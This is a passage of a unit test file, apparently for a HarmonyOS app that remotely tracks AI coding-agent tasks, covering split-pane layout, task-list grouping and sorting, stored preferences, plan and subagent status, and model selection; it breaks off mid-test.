      const lower = taskPaneLayout({ safeWidth: 940, safeHeight: 600, horizontalHover: true,
        aboveCrease: 270, belowCrease: 280 });
      expect(lower.lowerRegion).assertTrue();
      expect(lower.mode).assertEqual('single');
      expect(taskPaneLayout({ safeWidth: 940, safeHeight: 600, horizontalHover: true,
        aboveCrease: 270, belowCrease: 279 }).horizontalFold).assertFalse();
    });

    it('centersAFittingTitleInThePaneWithAsymmetricControls', 0, () => {
      const narrow = new TaskHeaderTitleSpace(320, 0, 112, 16);
      expect(narrow.titleX(64)).assertEqual(128);
      const wide = new TaskHeaderTitleSpace(820, 44, 92, 12);
      expect(wide.titleX(280)).assertEqual(270);
    });

    it('centersLargerTitleTextBetweenControlsWhenItDoesNotFitInTheMiddle', 0, () => {
      const trailingActions = new TaskHeaderTitleSpace(320, 0, 112, 16);
      expect(trailingActions.width()).assertEqual(176);
      expect(trailingActions.titleX(144)).assertEqual(32);
      expect(trailingActions.titleX(trailingActions.width())).assertEqual(16);
      const leadingActions = new TaskHeaderTitleSpace(320, 112, 44, 16);
      expect(leadingActions.width()).assertEqual(132);
      expect(leadingActions.titleX(120)).assertEqual(134);
    });

    it('fitsHeaderStatusAfterTheIndependentTitleAndYieldsAllSpaceToLongTitles', 0, () => {
      const space = new TaskHeaderTitleSpace(360, 44, 84, 12);
      expect(space.titleX(100)).assertEqual(130);
      expect(space.statusX(100, 4)).assertEqual(234);
      expect(space.statusWidth(100, 4, 30)).assertEqual(30);
      expect(space.titleX(170)).assertEqual(75);
      expect(space.statusWidth(170, 4, 30)).assertEqual(0);
      expect(space.width()).assertEqual(208);
      expect(space.statusWidth(space.width(), 4, 30)).assertEqual(0);
    });

    it('hidesHeaderStatusBelowItsReadableWidthIncludingAtLargerFontSizes', 0, () => {
      const space = new TaskHeaderTitleSpace(360, 44, 84, 12);
      expect(space.statusWidth(86, 4, 36)).assertEqual(37);
      expect(space.statusWidth(88, 4, 36)).assertEqual(36);
      expect(space.statusWidth(90, 4, 36)).assertEqual(0);
      expect(space.statusWidth(86, 4, 54)).assertEqual(0);
    });

    // Unit tier: a temporarily IME-compressed page cannot become the source of split eligibility.
    it('retainsLastNonImeWindowSampleAndAppliesTheEnterExitHeightBand', 0, () => {
      const pending = effectiveTaskSafeWindow(939, 0, 0);
      expect(isWideTaskLayout(939, pending.width, pending.height)).assertFalse();
      const resized = effectiveTaskSafeWindow(599, 939, 600);
      expect(resized.width).assertEqual(599);
      const cutout = effectiveTaskSafeWindow(780, 599, 600);
      expect(isWideTaskLayout(780, cutout.width, cutout.height)).assertFalse();
      // 输入法压缩页面高度时仍以窗口安全区高度为准，不在输入中收起双栏。
      const typing = effectiveTaskSafeWindow(939, 939, 492);
      expect(isWideTaskLayout(939, typing.width, typing.height)).assertTrue();
      expect(isWideTaskLayout(939, 939, 491)).assertFalse();
      expect(isWideTaskLayout(939, 939, 480, true)).assertTrue();
      expect(isWideTaskLayout(939, 939, 479, true)).assertFalse();
    });

    // Unit tier: exercise the route's one-shot handoff and the actual restore gate. Changing just one
    // scope field must not carry a previous account's or task's Worker/focus into the visible pane.
    // Unit, F02: the route identity test below doesn't cover a live resident hidden behind another
    // pane. An open and expanded Worker must survive inactivity but not a task or role change.
    it('preservesWorkerPaneIntentOnlyAcrossTemporaryInactivity', 0, () => {
      const suspended = workerPaneIntentAfterChange('inactive', true, true);
      expect(suspended.open && suspended.expanded).assertTrue();
      const taskChanged = workerPaneIntentAfterChange('task', suspended.open, suspended.expanded);
      const roleChanged = workerPaneIntentAfterChange('role', suspended.open, suspended.expanded);
      expect(taskChanged.open || taskChanged.expanded).assertFalse();
      expect(roleChanged.open || roleChanged.expanded).assertFalse();
    });

    // Unit, F03: snapshot identity tests don't cover asynchronous writes. One late edit while the
    // other pane is flushing must reach the stable handoff, along with the final focus/selection.
    it('onlyHandsOffAfterFlushingTheLatestDraftRevision', 0, async () => {
      let leadRevision = 1;
      const workerRevision = 3;
      let persisted = '';
      let handedOff = '';
      let passes = 0;
      await flushStableSplitDrafts(
        (): string => `${leadRevision}:${workerRevision}`,
        async (): Promise<void> => {
          const flushing = `${leadRevision}:${workerRevision}`;
          await Promise.resolve();
          if (++passes === 1) leadRevision += 1;
          persisted = flushing;
        },
        (): boolean => true,
        (): void => { handedOff = persisted; },
      );
      expect(handedOff).assertEqual('2:3');
      expect(passes).assertEqual(2);
    });

    // Unit, F03: an account/layout change during the wait must not commit the old route.
    it('abandonsDraftHandoffIfTheSourceStopsBeingCurrentDuringFlush', 0, async () => {
      let current = true;
      let committed = false;
      await flushStableSplitDrafts(
        (): string => '1:3',
        async (): Promise<void> => { await Promise.resolve(); current = false; },
        (): boolean => current,
        (): void => { committed = true; },
      );
      expect(committed).assertFalse();
    });

    it('handsCurrentTaskBackToSplitLayoutOnlyOnceAndRestoresOnlyMatchingIdentity', 0, () => {
      const snapshot = new TaskSplitDetailPresentation();
      snapshot.accountEpoch = 7;
      snapshot.deviceId = 'device-1';
      snapshot.sessionId = 'session-1';
      snapshot.workerId = 'worker-2';
      snapshot.workerPaneOpen = true;
      snapshot.workerExpanded = true;
      snapshot.leadPaneFraction = 0.6;
      snapshot.focus = 'worker-composer';
      snapshot.selectionStart = 2;
      snapshot.selectionEnd = 5;
      handoffTaskSplitRouteSelection('device-1', 'session-1', 'message-1', snapshot);
      const selection = consumeTaskSplitRouteSelection();
      expect(selection?.deviceId).assertEqual('device-1');
      expect(selection?.sessionId).assertEqual('session-1');
      expect(selection?.messageClientId).assertEqual('message-1');
      const restored = taskSplitPresentationFor(selection?.presentation, 7, 'device-1', 'session-1');
      expect(restored?.workerId).assertEqual('worker-2');
      expect(restored?.workerPaneOpen && restored?.workerExpanded).assertTrue();
      expect(restored?.leadPaneFraction).assertEqual(0.6);
      expect(restored?.focus).assertEqual('worker-composer');
      expect(restored?.selectionStart).assertEqual(2);
      expect(restored?.selectionEnd).assertEqual(5);
      expect(taskSplitPresentationFor(selection?.presentation, 8, 'device-1', 'session-1')).assertUndefined();
      expect(taskSplitPresentationFor(selection?.presentation, 7, 'device-2', 'session-1')).assertUndefined();
      expect(taskSplitPresentationFor(selection?.presentation, 7, 'device-1', 'session-2')).assertUndefined();
      expect(consumeTaskSplitRouteSelection()).assertNull();
    });

    // Unit tier: a snapshot queued by the previous login must not select that task
    // when the home page resumes, even if the next login visits the same device/task.
    it('discardsStaleSplitHandoffWithoutReplayingItForThePreviousAccount', 0, () => {
      const presentation = new TaskSplitDetailPresentation();
      presentation.accountEpoch = 7;
      presentation.deviceId = 'device-1';
      presentation.sessionId = 'session-1';
      handoffTaskSplitRouteSelection('device-1', 'session-1', '', presentation);
      const stale = consumeTaskSplitRouteSelection();
      expect(taskSplitPresentationFor(stale?.presentation, 8, 'device-1', 'session-1')).assertUndefined();
      const replay = consumeTaskSplitRouteSelection();
      expect(taskSplitPresentationFor(replay?.presentation, 7, 'device-1', 'session-1')).assertUndefined();
    });

    // Unit tier: a failed or timed-out route must not leak selection to a later visit.
    it('revokesAndExpiresOnlyTheMatchingSplitRouteAttempt', 0, () => {
      const startedAt = 1000;
      const failed = handoffTaskSplitRouteSelection('device', 'old', '', undefined, true, startedAt);
      cancelTaskSplitRouteSelection(failed);
      expect(consumeTaskSplitRouteSelection(failed, startedAt)).assertNull();
      const next = handoffTaskSplitRouteSelection('device', 'new', '', undefined, true, startedAt);
      cancelTaskSplitRouteSelection(failed);
      expect(consumeTaskSplitRouteSelection('', startedAt)).assertNull();
      expect(consumeTaskSplitRouteSelection(failed, startedAt)).assertNull();
      expect(consumeTaskSplitRouteSelection(next, startedAt)?.sessionId).assertEqual('new');
      expect(consumeTaskSplitRouteSelection(next, startedAt)).assertNull();
      const timedOut = handoffTaskSplitRouteSelection('device', 'late', '', undefined, true, startedAt);
      expect(consumeTaskSplitRouteSelection(timedOut, startedAt + TASK_SPLIT_HANDOFF_TTL_MS)).assertNull();
    });

    it('projectsTaskListCopyAndRelativeTimeLikeMobile', 0, () => {
      const session = new RemoteSession();
      session.title = 'New Maker';
      session.status = 'active';
      expect(taskDisplayTitle(session)).assertEqual('未命名任务');
      expect(taskPreviewText('  first\n  second  ')).assertEqual('first second');
      expect(taskProjectName('C:\\work\\cindy-harmony\\')).assertEqual('cindy-harmony');
      expect(taskProjectName('C:\\work\\cindy-harmony\\.cindy-worktrees\\feature-one')).assertEqual('cindy-harmony');
      expect(taskProjectName('/work/app/.claude/worktrees/feature-two')).assertEqual('app');
      expect(taskProjectKey('device-1', 'C:\\Work\\App\\')).assertEqual('device-1:c:/work/app');

      session.userSendAt = '2026-08-01T10:00:00.000Z';
      session.updatedAt = '2026-08-01T11:00:00.000Z';
      expect(taskActivityAt(session)).assertEqual('2026-08-01T10:00:00.000Z');
      session.lastActivityAt = '2026-08-01T09:00:00.000Z';
      expect(taskActivityAt(session)).assertEqual('2026-08-01T09:00:00.000Z');
      session.lastActivityAt = '';
      session.userSendAt = '';
      expect(taskActivityAt(session)).assertEqual('2026-08-01T11:00:00.000Z');

      const now = Date.parse('2026-08-01T12:00:00.000Z');
      expect(taskRelativeTime('2026-08-01T11:59:45.000Z', now)).assertEqual('刚刚');
      expect(taskRelativeTime('2026-08-01T11:35:00.000Z', now)).assertEqual('25 分钟');
      expect(taskRelativeTime('2026-07-30T12:00:00.000Z', now)).assertEqual('2 天');
      expect(taskVisibleOnHome(session)).assertEqual(true);
      session.orcaRole = 'worker';
      expect(taskVisibleOnHome(session)).assertEqual(false);
    });

    it('keepsTaskListRunningAheadOfStaleCompletedAttention', 0, () => {
      expect(resolveTaskRightStatus('completed', true, 0, true)).assertEqual('running');
      expect(resolveTaskRightStatus('completed', true, 0, false)).assertEqual('done');
      expect(resolveTaskRightStatus('error', true, 0, true)).assertEqual('error');
      expect(resolveTaskRightStatus('completed', true, 1, true)).assertEqual('waiting');
    });

    it('showsTaskListFloatingBarAtBothScrollBoundaries', 0, () => {
      expect(taskListShouldShowFloatingBarAtBoundary(0, false)).assertEqual(true);
      expect(taskListShouldShowFloatingBarAtBoundary(0, true)).assertEqual(true);
      expect(taskListShouldShowFloatingBarAtBoundary(160, true)).assertEqual(true);
      expect(taskListShouldShowFloatingBarAtBoundary(160, false)).assertEqual(false);
    });

    // v1.3.7: activity pushes must update rows without moving them during reading.
    // Existing sort tests miss late metadata; minimum input is B,A,C after A,B. Tier: Local Test.
    it('keepsVisibleTaskRowsStableUntilAnExplicitOrderReset', 0, () => {
      expect(JSON.stringify(stableTaskKeys(['b', 'a', 'c'], ['a', 'b']))).assertEqual('["a","b","c"]');
      expect(JSON.stringify(stableTaskKeys(['c', 'a'], ['a', 'b', 'c']))).assertEqual('["a","c"]');
      expect(JSON.stringify(stableTaskKeys(['b', 'a'], []))).assertEqual('["b","a"]');
    });

    it('hidesAndShowsDetailComposerAfterClearDirectionalScroll', 0, () => {
      let update = updateComposerScrollVisibility(0, -4, true);
      expect(update.action).assertEqual(COMPOSER_SCROLL_ACTION_NONE);
      expect(update.intent).assertEqual(-4);

      update = updateComposerScrollVisibility(update.intent, -6, true);
      expect(update.action).assertEqual(COMPOSER_SCROLL_ACTION_HIDE);
      expect(update.intent).assertEqual(0);

      update = updateComposerScrollVisibility(0, 8, true);
      expect(update.action).assertEqual(COMPOSER_SCROLL_ACTION_SHOW);
      expect(update.intent).assertEqual(0);
    });

    it('resetsComposerScrollIntentAcrossDirectionsAndProtectsEditing', 0, () => {
      let update = updateComposerScrollVisibility(-7, 2, true);
      expect(update.action).assertEqual(COMPOSER_SCROLL_ACTION_NONE);
      expect(update.intent).assertEqual(2);

      update = updateComposerScrollVisibility(update.intent, -11, false);
      expect(update.action).assertEqual(COMPOSER_SCROLL_ACTION_SHOW);
      expect(update.intent).assertEqual(0);
    });

    it('rebuildsTaskListRowsWhenVisibleSessionStateChanges', 0, () => {
      const session = new RemoteSession();
      session.id = 'session-stable-id';
      session.title = '旧标题';
      session.preview = '正在检查';
      session.agentKind = 'codex';
      session.status = 'active';
      session.updatedAt = '2026-08-17T08:00:00.000Z';

      const original = taskListEntryPresentationState(session, 'running');
      expect(taskListEntryPresentationState(session, 'running')).assertEqual(original);

      session.title = '绘画已经完成';
      const renamed = taskListEntryPresentationState(session, 'running');
      expect(renamed === original).assertEqual(false);

      session.preview = '已完成绘画';
      const previewUpdated = taskListEntryPresentationState(session, 'running');
      expect(previewUpdated === renamed).assertEqual(false);

      const completed = taskListEntryPresentationState(session, 'time');
      expect(completed === previewUpdated).assertEqual(false);
      expect(session.id).assertEqual('session-stable-id');
    });

    it('keepsAutomationTasksInDialoguesEvenWithProjectWorkdir', 0, () => {
      const project = new RemoteSession();
      project.title = 'Build Harmony';
      project.workspaceKind = 'project';
      project.workingDir = '/work/cindy-harmony';
      expect(taskListCategory(project)).assertEqual('projects');

      const dialogue = new RemoteSession();
      dialogue.title = 'Quick question';
      dialogue.workspaceKind = 'dialogue';
      dialogue.workingDir = '/tmp/assigned';
      expect(taskListCategory(dialogue)).assertEqual('dialogues');

      const emptyWorkspace = new RemoteSession();
      emptyWorkspace.title = 'No workspace';
      emptyWorkspace.workspaceKind = 'project';
      emptyWorkspace.workingDir = '';
      expect(taskListCategory(emptyWorkspace)).assertEqual('dialogues');

      const scheduler = new RemoteSession();
      scheduler.title = 'Daily check';
      scheduler.source = 'scheduler';
      scheduler.workspaceKind = 'project';
      scheduler.workingDir = '/work/cindy-harmony';
      expect(taskIsAutomation(scheduler)).assertEqual(true);
      expect(taskListCategory(scheduler)).assertEqual('automations');

      const legacySchedule = new RemoteSession();
      legacySchedule.title = '[Schedule] Weekly report';
      legacySchedule.workspaceKind = 'dialogue';
      legacySchedule.workingDir = '';
      expect(taskIsAutomation(legacySchedule)).assertEqual(true);
      expect(taskListCategory(legacySchedule)).assertEqual('automations');

      const archived = new RemoteSession();
      archived.status = 'archived';
      expect(taskVisibleInTaskList(archived, false)).assertEqual(false);
      expect(taskVisibleInTaskList(archived, true)).assertEqual(true);
      archived.status = 'deleted';
      expect(taskVisibleInTaskList(archived, true)).assertEqual(false);
    });

    // 真机反馈：自动化页有同项目的运行却平铺；原分类测试没有覆盖可见文件夹。
    // Unit：最小复现是同一电脑、同一项目的两条自动化记录。
    // 直接验证页面的 projectTaskListEntries 投影，并区分跨设备和没有项目两个分支。
    it('groupsAutomationRunsByOwningProjectAndDeviceWithoutReorderingMembers', 0, () => {
      const recent = new TaskListEntry();
      recent.deviceId = 'desktop-a';
      recent.session.id = 'recent';
      recent.session.source = 'scheduler';
      recent.session.projectDir = '/work/cindy';
      recent.session.workingDir = '/work/sibling-worktree';
      const earlier = new TaskListEntry();
      earlier.deviceId = 'desktop-a';
      earlier.session.id = 'earlier';
      earlier.session.title = '[Schedule] Weekly report';
      earlier.session.workingDir = '/work/cindy/';
      const otherDevice = new TaskListEntry();
      otherDevice.deviceId = 'desktop-b';
      otherDevice.session.source = 'scheduler';
      otherDevice.session.workingDir = '/work/cindy';
      const noProject = new TaskListEntry();
      noProject.deviceId = 'desktop-a';
      noProject.session.source = 'scheduler';
      noProject.session.workspaceKind = 'dialogue';
      noProject.session.workingDir = '/tmp/dialogue';
      const regular = new TaskListEntry();
      regular.deviceId = 'desktop-a';
      regular.session.workingDir = '/work/cindy';
      const entries = [recent, noProject, regular, otherDevice, earlier];
      const automation = projectTaskListEntries(entries, 'automations');
      expect(automation.groups.length).assertEqual(2);
      expect(automation.groups[0].title).assertEqual('cindy');
      expect(automation.groups[0].entries.map((entry: TaskListEntry) => entry.session.id).join(','))
        .assertEqual('recent,earlier');
      expect(automation.groups[1].entries[0] === otherDevice).assertTrue();
      expect(automation.ungrouped.length).assertEqual(1);
      expect(automation.ungrouped[0] === noProject).assertTrue();
      const projects = projectTaskListEntries(entries, 'projects');
      expect(projects.groups.length).assertEqual(1);
      expect(projects.groups[0].entries.length).assertEqual(1);
      expect(projects.groups[0].entries[0] === regular).assertTrue();
    });

    // Unit: reuse the same snapshot when switching the header scope; old grouping tests never switch devices.
    it('reprojects project and automation folders when switching host scope', 0, () => {
      const projectA = new TaskListEntry();
      projectA.deviceId = 'a';
      projectA.session.workingDir = '/project';
      const projectB = new TaskListEntry();
      projectB.deviceId = 'b';
      projectB.session.workingDir = '/project';
      const automationB = new TaskListEntry();
      automationB.deviceId = 'b';
      automationB.session.workingDir = '/project';
      automationB.session.source = 'scheduler';
      const snapshot = [projectA, projectB, automationB];
      const a = taskEntriesForDeviceScope(snapshot, 'a');
      const b = taskEntriesForDeviceScope(snapshot, 'b');
      expect(projectTaskListEntries(a, 'projects').groups[0].deviceId).assertEqual('a');
      expect(projectTaskListEntries(a, 'automations').groups.length).assertEqual(0);
      expect(projectTaskListEntries(b, 'projects').groups[0].deviceId).assertEqual('b');
      expect(projectTaskListEntries(b, 'automations').groups[0].deviceId).assertEqual('b');
      expect(projectTaskListEntries(taskEntriesForDeviceScope(snapshot, ''), 'projects').groups.length).assertEqual(2);
    });

    // Unit: minimum collision is two authorized hosts with the same partner name and IDs.
    // The device scope updates tasks but must not hide either partner or change their targets.
    it('keeps_account_partners_when_the_task_scope_changes_and_routes_duplicate_names_by_host', 0, () => {
      const first = new TeammateRosterEntry();
      const second = new TeammateRosterEntry();
      first.deviceId = 'a'; second.deviceId = 'b';
      first.id = 'same'; second.id = 'same';
      first.name = 'Partner'; second.name = 'Partner';
      first.session.id = 'task'; second.session.id = 'task';
      const hosts: Set<string> = new Set(['a', 'b']);
      const roster = [first, second];
      const tasks = [homeTeammateTask(first), homeTeammateTask(second)];
      for (const scope of ['', 'a', 'b']) {
        const partners = homeTeammates(roster, hosts, hosts, true);
        expect(partners.length).assertEqual(2);
        expect(taskEntriesForDeviceScope(tasks, scope).length).assertEqual(scope ? 1 : 2);
        expect(homeTeammateKey(partners[0]) === homeTeammateKey(partners[1])).assertFalse();
      }
      expect(homeTeammateTask(first).deviceId).assertEqual('a');
      expect(homeTeammateTask(second).deviceId).assertEqual('b');
      expect(homeTeammateTask(second).key).assertEqual('b:task');
    });

    it('sortsTaskListByRecencyAlphabetAndSourceDefault', 0, () => {
      const alpha = new RemoteSession();
      alpha.id = 'alpha';
      alpha.title = 'alpha 任务';
      alpha.userSendAt = '2026-08-01T10:00:00.000Z';
      const bravo = new RemoteSession();
      bravo.id = 'bravo';
      bravo.title = 'Bravo 任务';
      bravo.userSendAt = '2026-08-01T11:00:00.000Z';

      const recent = [alpha, bravo];
      recent.sort((left: RemoteSession, right: RemoteSession) =>
        compareTaskSessionsForList(left, right, 'recency'));
      expect(recent[0].id).assertEqual('bravo');
      expect(recent[1].id).assertEqual('alpha');

      const alphabetic = [bravo, alpha];
      alphabetic.sort((left: RemoteSession, right: RemoteSession) =>
        compareTaskSessionsForList(left, right, 'alphabetic'));
      expect(alphabetic[0].id).assertEqual('alpha');
      expect(alphabetic[1].id).assertEqual('bravo');
      expect(compareTaskListLabels('alpha', 'Bravo') < 0).assertEqual(true);

      // 默认排序不施加客户端比较，调用方可保留被控端提供的原始稳定顺序。
      expect(compareTaskSessionsForList(bravo, alpha, 'default')).assertEqual(0);
    });

    it('persistsUsageTabAndMigratesAutomationIntoDialogues', 0, () => {
      const preferences = new TaskListPreferences();
      preferences.activeListTab = 'automations';
      preferences.sortMode = 'alphabetic';
      preferences.projectOrder = 'custom';
      preferences.manualProjectOrder = ['desktop-a:/repo', 'desktop-a:/repo'];
      preferences.searchQuery = '巡检';
      const serialized = serializeTaskListPreferences(preferences);
      const roundTrip = parseTaskListPreferences(serialized);
      expect(roundTrip.activeListTab).assertEqual('automations');
      expect(roundTrip.sortMode).assertEqual('alphabetic');
      expect(roundTrip.projectOrder).assertEqual('custom');
      expect(roundTrip.manualProjectOrder.length).assertEqual(1);
      expect(roundTrip.manualProjectOrder[0]).assertEqual('desktop-a:/repo');
      expect(roundTrip.searchQuery).assertEqual('巡检');

      const invalidSort = parseTaskListPreferences(JSON.stringify({ sortMode: 'unknown' }));
      expect(invalidSort.sortMode).assertEqual('recency');
      expect(serializeTaskListPreferences(new TaskListPreferences()).indexOf('sortMode')).assertEqual(-1);

      const legacy = parseTaskListPreferences(JSON.stringify({
        activeListTab: 'dialogues',
        statusFilter: 'automation',
        projectFilterKeys: ['device:/work/app'],
        agentFilter: 'codex',
        activityFilter: '7d',
      }));
      expect(legacy.activeListTab).assertEqual('dialogues');
      expect(parseTaskListPreferences('{"activeListTab":"automations"}').activeListTab).assertEqual('automations');
      const migrated = serializeTaskListPreferences(legacy);
      expect(migrated.indexOf('statusFilter')).assertEqual(-1);
      expect(migrated.indexOf('projectFilterKeys')).assertEqual(-1);
      expect(migrated.indexOf('agentFilter')).assertEqual(-1);
      expect(migrated.indexOf('activityFilter')).assertEqual(-1);
    });

    it('rejectsFailedInvokeResultsBeforeMarkingTopicSubscribed', 0, () => {
      const okEnvelope = new Envelope();
      const okPayload: Record<string, Object> = {};
      okPayload['ok'] = true;
      okEnvelope.payload = okPayload;
      assertInvokeSucceeded(okEnvelope);

      const failedEnvelope = new Envelope();
      const failedPayload: Record<string, Object> = {};
      failedPayload['ok'] = false;
      const error: Record<string, Object> = {};
      error['code'] = 'REMOTE_DISABLED';
      error['message'] = 'remote control disabled';
      failedPayload['error'] = error;
      failedEnvelope.payload = failedPayload;
      let rejected = false;
      try {
        assertInvokeSucceeded(failedEnvelope);
      } catch (caught) {
        rejected = caught instanceof DlError
          && caught.code === 'REMOTE_DISABLED'
          && caught.message === 'remote control disabled';
      }
      expect(rejected).assertEqual(true);
    });

    it('onlyAutoRetriesConnectionErrorsThatWereNotSent', 0, () => {
      expect(isSafeUnsentDlError(new DlError('NOT_CONNECTED', 'offline'))).assertEqual(true);
      expect(isSafeUnsentDlError(new DlError('BACKPRESSURE', 'busy'))).assertEqual(true);
      expect(isSafeUnsentDlError(new DlError('NOT_CONNECTED', 'ack lost', true))).assertEqual(false);
      expect(isSafeUnsentDlError(new DlError('INVOKE_TIMEOUT', 'timeout', true))).assertEqual(false);
    });

    it('keepsCancelledCodexPlansAliveAndSealsSuccessfulOnes', 0, () => {
      const step: Record<string, Object> = {};
      step['step'] = '同步鸿蒙';
      step['status'] = 'in_progress';
      const input: Record<string, Object> = {};
      input['plan'] = [step];
      const cancelled = planToolMessage('cancelled-plan', 'update_plan', input, 'plan:turn-cancelled');
      applyCodexPlanSnapshotOnDone(
        [cancelled], [step], 'turn-cancelled', 'completed', 100, true);
      expect(planRowSealed(cancelled)).assertEqual(false);
      expect(planRowTurnFailed(cancelled)).assertEqual(true);

      const successful = planToolMessage('successful-plan', 'update_plan', input, 'plan:turn-success');
      applyCodexPlanSnapshotOnDone(
        [successful], [step], 'turn-success', 'completed', 200, false);
      expect(planRowSealed(successful)).assertEqual(true);
      expect(successful.terminalPlanAtMs).assertEqual(200);
    });

    it('keepsExplicitFailedPlanStampAheadOfLegacyTurnUsageSeal', 0, () => {
      const raw: Record<string, Object> = {};
      raw['role'] = 'tool_use';
      const content: Record<string, Object> = {};
      content['turnCompleted'] = false;
      raw['content'] = content;
      const agentMeta: Record<string, Object> = {};
      const usage: Record<string, Object> = {};
      usage['inputTokens'] = 1;
      agentMeta['turnUsageDetails'] = usage;
      raw['agentMeta'] = agentMeta;
      const parsed = parseMessage(raw);
      expect(parsed.hasTurnCompleted).assertEqual(true);
      expect(parsed.turnCompleted).assertEqual(false);
      expect(planRowTurnFailed(parsed)).assertEqual(true);
    });

    it('stampsOnlyTheCurrentCodexPlanAcrossSteerRows', 0, () => {
      const step: Record<string, Object> = {};
      step['step'] = '继续排查';
      step['status'] = 'in_progress';
      const input: Record<string, Object> = {};
      input['plan'] = [step];
      const oldPlan = planToolMessage('old-plan', 'update_plan', input, 'plan:old');
      const boundary = userBoundary('new-turn');
      const currentPlan = planToolMessage('current-plan', 'update_plan', input, 'plan:current');
      const steer = userBoundary('steer');
      steer.agentMeta['delivery'] = 'steer';
      const messages = [oldPlan, boundary, currentPlan, steer];
      expect(markCodexPlanTurnFailed(messages)).assertEqual(true);
      expect(planRowTurnFailed(currentPlan)).assertEqual(true);
      expect(planRowTurnFailed(oldPlan)).assertEqual(false);
    });

    it('usesTerminalPlanSealsAsHardPlanSessionBoundaries', 0, () => {
      const step: Record<string, Object> = {};
      step['step'] = '未勾完但本轮成功';
      step['status'] = 'pending';
      const input: Record<string, Object> = {};
      input['plan'] = [step];
      const first = planToolMessage('sealed-plan', 'update_plan', input, 'plan:first');
      first.terminalPlanSnapshot = true;
      const second = planToolMessage('next-plan', 'update_plan', input, 'plan:second');
      expect(findTodoPlanInsertions([first, second]).size).assertEqual(2);
    });

    it('distinguishesSubagentLaunchReceiptsFromRealTerminalResults', 0, () => {
      const spawnInput: Record<string, Object> = {};
      spawnInput['name'] = 'reviewer';
      expect(deriveAgentTaskStatus(
        'running', 'collab:spawn', JSON.stringify(spawnInput), 'reviewer')).assertEqual('running');
      expect(deriveAgentTaskStatus(
        'running', 'Agent', '{}', 'Async agent launched successfully.')).assertEqual('running');
      expect(deriveAgentTaskStatus(
        'running', 'collab:spawnAgent', '{}', 'reviewer: active')).assertEqual('running');
      expect(deriveAgentTaskStatus(
        'running', 'collab:spawnAgent', '{}', 'reviewer: completed')).assertEqual('completed');
      expect(deriveAgentTaskStatus(
        'failed', 'collab:spawnAgent', '{}', 'reviewer: completed')).assertEqual('failed');
    });

    it('restoresPersistedSubagentTerminalStatusAcrossHistoryAndPartialRows', 0, () => {
      const raw: Record<string, Object> = {};
      raw['id'] = 'agent-use-1';
      raw['role'] = 'tool_use';
      const content: Record<string, Object> = {};
      content['toolName'] = 'Agent';
      content['toolUseId'] = 'agent-use-1';
      raw['content'] = content;
      const agentMeta: Record<string, Object> = {};
      agentMeta['agentTaskStatus'] = 'failed';
      raw['agentMeta'] = agentMeta;
      const parsed = parseMessage(raw);
      expect(parsed.agentTaskStatus).assertEqual('failed');
      expect(deriveAgentTaskStatus('running', 'Agent', '{}', '', parsed.agentTaskStatus))
        .assertEqual('failed');

      const existing = new RemoteMessage();
      existing.id = 'agent-use-2';
      existing.role = 'tool_use';
      existing.agentTaskStatus = 'completed';
      const latest = new RemoteMessage();
      latest.id = 'agent-use-2';
      latest.role = 'tool_use';
      const mergedMissingStatus = reconcileLatestMessageWindow(
        [existing], [latest], false, null, false);
      expect(mergedMissingStatus.items[0].agentTaskStatus).assertEqual('completed');

      const completeExisting = new RemoteMessage();
      completeExisting.id = 'agent-use-3';
      completeExisting.role = 'tool_use';
      completeExisting.agentMeta['remoteContentTruncated'] = false;
      const truncatedLatest = new RemoteMessage();
      truncatedLatest.id = 'agent-use-3';
      truncatedLatest.role = 'tool_use';
      truncatedLatest.agentMeta['remoteContentTruncated'] = true;
      truncatedLatest.agentTaskStatus = 'stopped';
      const mergedTruncated = reconcileLatestMessageWindow(
        [completeExisting], [truncatedLatest], false, null, false);
      expect(mergedTruncated.items[0].agentTaskStatus).assertEqual('stopped');
    });

    it('keepsSubagentDetailOnTheLatestNestedRenderTree', 0, () => {
      const parent = new RenderSubagentGroupItem();
      parent.type = 'subagent_group';
      parent.key = 'subagent-parent';
      const nested = new RenderSubagentGroupItem();
      nested.type = 'subagent_group';
      nested.key = 'subagent-nested';
      parent.children = [nested];
      const work = new RenderWorkGroupItem();
      work.type = 'work_group';
      work.children = [parent];

      expect(findSubagentGroupByKey([work], 'subagent-nested')?.key ?? '')
        .assertEqual('subagent-nested');
      expect(findSubagentGroupByKey([work], 'subagent-missing')).assertEqual(null);
      expect(subagentStatusLabel('failed')).assertEqual('失败');
      expect(subagentStatusLabel('stopped')).assertEqual('已停止');
      expect(subagentStatusLabel('running')).assertEqual('正在协作');
    });

    it('deduplicatesLegacyDefaultAndAskPermissionModes', 0, () => {
      const rows: Object[] = ['default', 'ask', 'ask', 'plan', 'acceptEdits'];
      const options = parseChoiceOptions(rows, true);
      expect(options.length).assertEqual(2);
      expect(options[0].id).assertEqual('ask');
      expect(options[1].id).assertEqual('acceptEdits');
      expect(selectedPermissionModeLabel(options, 'acceptEdits')).assertEqual('自动接受编辑');
      expect(selectedPermissionModeLabel(options, 'auto')).assertEqual('自动');
      expect(selectedPermissionModeLabel(options, '')).assertEqual('权限模式');
    });

    it('reconcilesEffortWhenSwitchingComposerModels', 0, () => {
      const rawModel: Record<string, Object> = {};
      rawModel['id'] = 'model-a';
      rawModel['efforts'] = ['medium', 'high'];
      rawModel['defaultEffort'] = 'high';
      const model = parseModelOptions([rawModel])[0];
      expect(reconcileModelEffort(model, 'medium')).assertEqual('medium');
      expect(reconcileModelEffort(model, 'low')).assertEqual('high');

      const rawNoEffortModel: Record<string, Object> = {};
      rawNoEffortModel['id'] = 'model-b';
      const noEffortModel = parseModelOptions([rawNoEffortModel])[0];
      expect(reconcileModelEffort(noEffortModel, 'high')).assertEqual('');
    });

    it('resolvesRemoteNewSessionDefaultModelPerAgentAndKeepsProviderIdentity', 0, () => {
      // 远端 v3 标记：只认当前 agent 的标记，按 sortOrder 取第一个，
      // 并保留候选原始 provider 身份（同名模型不得跨 provider 合并）。
      const piModel: Record<string, Object> = {};
      piModel['id'] = 'shared-model';
      piModel['name'] = 'Shared Model';
      piModel['newSessionDefault'] = ['pi'];
      piModel['sortOrder'] = 20;
      const piModels: Record<string, Object> = {};
      piModels['pi'] = [piModel];
      const piProvider: Record<string, Object> = {};
      piProvider['id'] = 'provider-pi';
      piProvider['name'] = 'Pi Provider';
      piProvider['connected'] = true;
      piProvider['agents'] = ['pi'];
      piProvider['models'] = piModels;

      // 同 id、更小 sortOrder，但只标记给 claude-code：不得被 pi 选中。
      const ccModel: Record<string, Object> = {};
      ccModel['id'] = 'shared-model';
      ccModel['name'] = 'Shared Model';
      ccModel['newSessionDefault'] = ['claude-code'];
      ccModel['sortOrder'] = 1;
